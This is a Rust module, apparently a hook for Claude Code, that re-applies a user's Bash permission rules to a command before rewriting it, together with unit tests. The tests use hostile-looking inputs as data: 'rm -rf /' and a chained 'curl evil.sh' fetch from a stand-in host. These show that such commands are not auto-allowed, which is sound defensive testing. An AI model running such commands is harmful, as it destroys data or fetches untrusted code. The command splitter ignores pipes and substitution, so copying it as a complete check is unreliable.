//! Mirrors the user's own Bash permission rules for the *original* command.
//!
//! Claude Code evaluates permission rules against the command a hook returns.
//! After we rewrite `cargo test` to `ao run -c 'cargo test'`, a user's
//! `Bash(cargo test:*)` allow rule would no longer match (prompting every time)
//! and a `deny` rule could be sidestepped. So the hook re-applies the user's
//! rules to the original command itself, and only ever *narrows* behaviour:
//!
//! * any deny/ask rule matches  -> do not rewrite (normal flow sees the original)
//! * every segment is allowed   -> rewrite and mark `allow` (user already allowed it)
//! * otherwise                  -> rewrite, no decision (normal prompt applies)

use serde_json::Value;
use std::path::Path;

#[derive(Debug, PartialEq, Eq)]
pub enum Verdict {
    Allow,
    Neutral,
    Blocked,
}

#[derive(Default)]
pub struct Rules {
    allow: Vec<String>,
    block: Vec<String>, // deny + ask
}

fn bash_patterns(v: &Value, key: &str) -> Vec<String> {
    v.pointer(&format!("/permissions/{key}"))
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .filter_map(|r| {
            let r = r.trim();
            if r == "Bash" {
                Some("*".to_string())
            } else {
                r.strip_prefix("Bash(")
                    .and_then(|x| x.strip_suffix(')'))
                    .map(str::to_string)
            }
        })
        .collect()
}

fn glob(pat: &str, text: &str) -> bool {
    let parts: Vec<&str> = pat.split('*').collect();
    if parts.len() == 1 {
        return pat == text;
    }
    let mut pos = 0usize;
    for (i, part) in parts.iter().enumerate() {
        if i == 0 {
            if !text.starts_with(part) {
                return false;
            }
            pos = part.len();
        } else if i == parts.len() - 1 {
            return text.len() >= pos + part.len() && text[pos..].ends_with(part);
        } else if let Some(f) = text[pos..].find(part) {
            pos += f + part.len();
        } else {
            return false;
        }
    }
    true
}

fn matches(pat: &str, seg: &str) -> bool {
    if pat == "*" {
        return true;
    }
    if let Some(prefix) = pat.strip_suffix(":*") {
        return seg == prefix || seg.starts_with(&format!("{prefix} "));
    }
    glob(pat, seg)
}

fn segments(command: &str) -> Vec<&str> {
    command
        .split("&&")
        .flat_map(|s| s.split("||"))
        .flat_map(|s| s.split(';'))
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect()
}

impl Rules {
    pub fn from_settings(docs: &[Value]) -> Self {
        let mut r = Rules::default();
        for d in docs {
            r.allow.extend(bash_patterns(d, "allow"));
            r.block.extend(bash_patterns(d, "deny"));
            r.block.extend(bash_patterns(d, "ask"));
        }
        r
    }

    /// User, project and project-local settings, in that order.
    pub fn load(cwd: &Path) -> Self {
        let home = std::env::var_os("HOME").map(std::path::PathBuf::from);
        let files = [
            home.map(|h| h.join(".claude/settings.json")),
            Some(cwd.join(".claude/settings.json")),
            Some(cwd.join(".claude/settings.local.json")),
        ];
        let docs: Vec<Value> = files
            .into_iter()
            .flatten()
            .filter_map(|p| std::fs::read_to_string(p).ok())
            .filter_map(|s| serde_json::from_str(&s).ok())
            .collect();
        Self::from_settings(&docs)
    }

    pub fn verdict(&self, command: &str) -> Verdict {
        let segs = segments(command);
        if segs.is_empty() {
            return Verdict::Neutral;
        }
        if segs
            .iter()
            .any(|s| self.block.iter().any(|p| matches(p, s)))
        {
            return Verdict::Blocked;
        }
        if segs
            .iter()
            .all(|s| self.allow.iter().any(|p| matches(p, s)))
        {
            Verdict::Allow
        } else {
            Verdict::Neutral
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn rules(allow: &[&str], deny: &[&str], ask: &[&str]) -> Rules {
        Rules::from_settings(&[json!({"permissions":{"allow":allow,"deny":deny,"ask":ask}})])
    }

    #[test]
    fn prefix_wildcard_and_exact_forms() {
        let r = rules(
            &["Bash(cargo test:*)", "Bash(git status)", "Bash(npm run *)"],
            &[],
            &[],
        );
        assert_eq!(r.verdict("cargo test"), Verdict::Allow);
        assert_eq!(r.verdict("cargo test --all"), Verdict::Allow);
        assert_eq!(
            r.verdict("cargo testing"),
            Verdict::Neutral,
            "word boundary"
        );
        assert_eq!(r.verdict("git status"), Verdict::Allow);
        assert_eq!(
            r.verdict("git status -s"),
            Verdict::Neutral,
            "exact means exact"
        );
        assert_eq!(r.verdict("npm run build"), Verdict::Allow);
        assert_eq!(r.verdict("rm -rf /"), Verdict::Neutral);
    }

    #[test]
    fn every_segment_must_be_allowed() {
        let r = rules(&["Bash(cargo build:*)"], &[], &[]);
        assert_eq!(
            r.verdict("cargo build && cargo build --release"),
            Verdict::Allow
        );
        assert_eq!(r.verdict("cargo build && curl evil.sh"), Verdict::Neutral);
    }

    #[test]
    fn deny_and_ask_always_win() {
        let r = rules(&["Bash"], &["Bash(git push:*)"], &["Bash(docker build:*)"]);
        assert_eq!(r.verdict("git push origin main"), Verdict::Blocked);
        assert_eq!(r.verdict("cargo test && git push"), Verdict::Blocked);
        assert_eq!(r.verdict("docker build ."), Verdict::Blocked);
        assert_eq!(
            r.verdict("cargo test"),
            Verdict::Allow,
            "bare Bash allows the rest"
        );
    }

    #[test]
    fn no_rules_is_neutral_and_other_tools_ignored() {
        assert_eq!(Rules::default().verdict("cargo test"), Verdict::Neutral);
        let r = rules(&["Read(*)", "WebFetch"], &[], &[]);
        assert_eq!(r.verdict("cargo test"), Verdict::Neutral);
    }
}
